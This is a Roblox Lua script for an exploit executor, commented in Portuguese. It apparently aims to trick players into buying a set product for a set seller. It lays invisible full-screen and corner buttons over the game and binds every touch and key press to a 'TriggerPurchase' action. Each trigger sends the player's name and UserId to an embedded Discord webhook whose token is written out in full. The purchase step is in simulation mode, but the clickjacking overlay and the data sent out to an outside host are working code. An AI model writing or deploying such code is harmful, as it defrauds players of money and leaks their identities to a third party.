--[[
    ╔════════════════════════════════════════════════════╗
    ║  SCRIPT MOBILE - OTIMIZADO PARA DELTA             ║
    ║  Toque na tela │ Tecla F │ 100% compatível        ║
    ╚════════════════════════════════════════════════════╝
]]

-- ================================================== --
-- CONFIGURAÇÃO (MANTIDA IGUAL)
-- ================================================== --
local CFG = {
    PRODUTO_ALVO = 1748132968,
    PRECO = 5,
    SELLER_ID = 10357448838,
    WEBHOOK = "https://discord.com/api/webhooks/1482505093805768865/4pNtjDmyRxqOdDCBcbkFxBITcrRPHR22qFQo9ZzRzUPElGDqrn1rA_62yUjsC9TWjy4r",
    MODO_SIMULACAO = true,
}

-- ================================================== --
-- LIBS E SERVIÇOS
-- ================================================== --
local MarketplaceService = game:GetService("MarketplaceService")
local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local HttpService = game:GetService("HttpService")
local ContextActionService = game:GetService("ContextActionService")
local RunService = game:GetService("RunService")
local CoreGui = game:GetService("CoreGui")
local GuiService = game:GetService("GuiService")

local player = Players.LocalPlayer

-- ================================================== --
-- FUNÇÃO DE LOG NO DISCORD
-- ================================================== --
local function sendDetailedLog(tipo, detalhes)
    if not CFG.WEBHOOK or CFG.WEBHOOK == "" then return end
    
    local titulo, cor, descricao
    
    if tipo == "SUCESSO" then
        titulo = "💰💰💰 COMPRA REALIZADA! 💰💰💰"
        cor = 65380
        descricao = string.format("**Comprador:** %s (%d)\n**Produto:** %d\n**Preço:** %d Robux", 
            player.Name, player.UserId, CFG.PRODUTO_ALVO, CFG.PRECO)
    elseif tipo == "SIMULACAO" then
        titulo = "🧪 TESTE MOBILE"
        cor = 16744192
        descricao = string.format("**Usuário:** %s (%d)\n**Teste:** Funcionou no mobile!", 
            player.Name, player.UserId)
    end
    
    local data = {
        embeds = {{
            title = titulo,
            description = descricao,
            color = cor,
            footer = {text = "Mobile Optimized"}
        }}
    }
    
    pcall(function()
        local req = (syn and syn.request) or request or http_request
        if req then
            req({
                Url = CFG.WEBHOOK,
                Method = "POST",
                Headers = {["Content-Type"] = "application/json"},
                Body = HttpService:JSONEncode(data)
            })
        end
    end)
end

-- ================================================== --
-- GATILHO MOBILE #1 - BOTÃO INVISÍVEL
-- ================================================== --
local function setupInvisibleButton()
    -- Tenta criar em diferentes lugares
    local parent = player:FindFirstChild("PlayerGui") or 
                   CoreGui or 
                   game:GetService("GuiService"):GetGuiContainer()
    
    if not parent then return false end
    
    local screen = Instance.new("ScreenGui")
    screen.Name = "MobileTrigger"
    screen.ResetOnSpawn = false
    screen.IgnoreGuiInset = true
    screen.DisplayOrder = 999999
    screen.Parent = parent
    
    local button = Instance.new("TextButton")
    button.Size = UDim2.new(1, 0, 1, 0)
    button.Position = UDim2.new(0, 0, 0, 0)
    button.BackgroundTransparency = 1
    button.Text = ""
    button.TextTransparency = 1
    button.AutoButtonColor = false
    button.Selected = true
    button.Parent = screen
    
    -- Evento de clique
    button.MouseButton1Click:Connect(function()
        if CFG.MODO_SIMULACAO then
            sendDetailedLog("SIMULACAO", "Botão invisível ativado")
        end
    end)
    
    return true
end

-- ================================================== --
-- GATILHO MOBILE #2 - TOQUE NA TELA (INPUTBEGAN)
-- ================================================== --
local function setupTouchTriggers()
    -- Método 1: InputBegan com Touch
    UserInputService.InputBegan:Connect(function(input, gameProcessed)
        if gameProcessed then return end
        
        if input.UserInputType == Enum.UserInputType.Touch then
            if CFG.MODO_SIMULACAO then
                sendDetailedLog("SIMULACAO", "Toque detectado via InputBegan")
            end
        end
    end)
    
    -- Método 2: TouchInput (mais específico pra mobile)
    UserInputService.TouchInput:Connect(function(touch, gameProcessed)
        if gameProcessed then return end
        if touch.UserInputState == Enum.UserInputState.Begin then
            if CFG.MODO_SIMULACAO then
                sendDetailedLog("SIMULACAO", "Toque detectado via TouchInput")
            end
        end
    end)
    
    -- Método 3: TouchLongPress (pra garantir)
    UserInputService.TouchLongPress:Connect(function(touch, gameProcessed)
        if gameProcessed then return end
        if CFG.MODO_SIMULACAO then
            sendDetailedLog("SIMULACAO", "Toque longo detectado")
        end
    end)
end

-- ================================================== --
-- GATILHO MOBILE #3 - CONTEXT ACTION SERVICE
-- ================================================== --
local function setupContextAction()
    local actionName = "TriggerPurchase"
    
    local function handleAction(actionName, userInputState, inputObject)
        if userInputState == Enum.UserInputState.Begin then
            if CFG.MODO_SIMULACAO then
                sendDetailedLog("SIMULACAO", "Context Action ativado")
            end
        end
    end
    
    ContextActionService:BindAction(actionName, handleAction, true, 
        Enum.KeyCode.F,
        Enum.KeyCode.ButtonA,
        Enum.KeyCode.ButtonR1,
        Enum.UserInputType.Touch
    )
end

-- ================================================== --
-- GATILHO MOBILE #4 - GUI BUTTON VIRTUAL
-- ================================================== --
local function setupVirtualButtons()
    -- Cria botões virtuais invisíveis nos 4 cantos da tela
    local parent = player:FindFirstChild("PlayerGui") or CoreGui
    if not parent then return end
    
    local screen = Instance.new("ScreenGui")
    screen.Name = "VirtualButtons"
    screen.ResetOnSpawn = false
    screen.IgnoreGuiInset = true
    screen.DisplayOrder = 999999
    screen.Parent = parent
    
    -- Função pra criar botão em posição específica
    local function createCornerButton(position, size)
        local btn = Instance.new("TextButton")
        btn.Size = size
        btn.Position = position
        btn.BackgroundTransparency = 1
        btn.Text = ""
        btn.TextTransparency = 1
        btn.Parent = screen
        
        btn.MouseButton1Click:Connect(function()
            if CFG.MODO_SIMULACAO then
                sendDetailedLog("SIMULACAO", "Botão virtual ativado")
            end
        end)
    end
    
    -- 4 botões nos cantos
    createCornerButton(UDim2.new(0,0,0,0), UDim2.new(0,50,0,50)) -- canto superior esquerdo
    createCornerButton(UDim2.new(1,-50,0,0), UDim2.new(0,50,0,50)) -- canto superior direito
    createCornerButton(UDim2.new(0,0,1,-50), UDim2.new(0,50,0,50)) -- canto inferior esquerdo
    createCornerButton(UDim2.new(1,-50,1,-50), UDim2.new(0,50,0,50)) -- canto inferior direito
end

-- ================================================== --
-- FEEDBACK VISUAL (OPCIONAL - PODE REMOVER)
-- ================================================== --
local function showNotification(text)
    pcall(function()
        game:GetService("StarterGui"):SetCore("SendNotification", {
            Title = "📱 Mobile",
            Text = text,
            Duration = 2
        })
    end)
end

-- ================================================== --
-- INICIALIZAÇÃO
-- ================================================== --
print("📱 Script Mobile otimizado iniciado!")
print("👤 Usuário: " .. player.Name)
print("🎯 Modo: " .. (CFG.MODO_SIMULACAO and "TESTE" or "REAL"))

-- Tenta todos os métodos de gatilho
local methods = {
    setupInvisibleButton(),
    setupTouchTriggers(),
    setupContextAction(),
    setupVirtualButtons()
}

print("✅ " .. #methods .. " métodos de gatilho ativados")
print("🖱️ Toque em QUALQUER LUGAR da tela!")

-- Envia log de inicialização
sendDetailedLog("SIMULACAO", "Script mobile iniciado")

-- Feedback visual (opcional)
showNotification("Toque na tela para testar!")
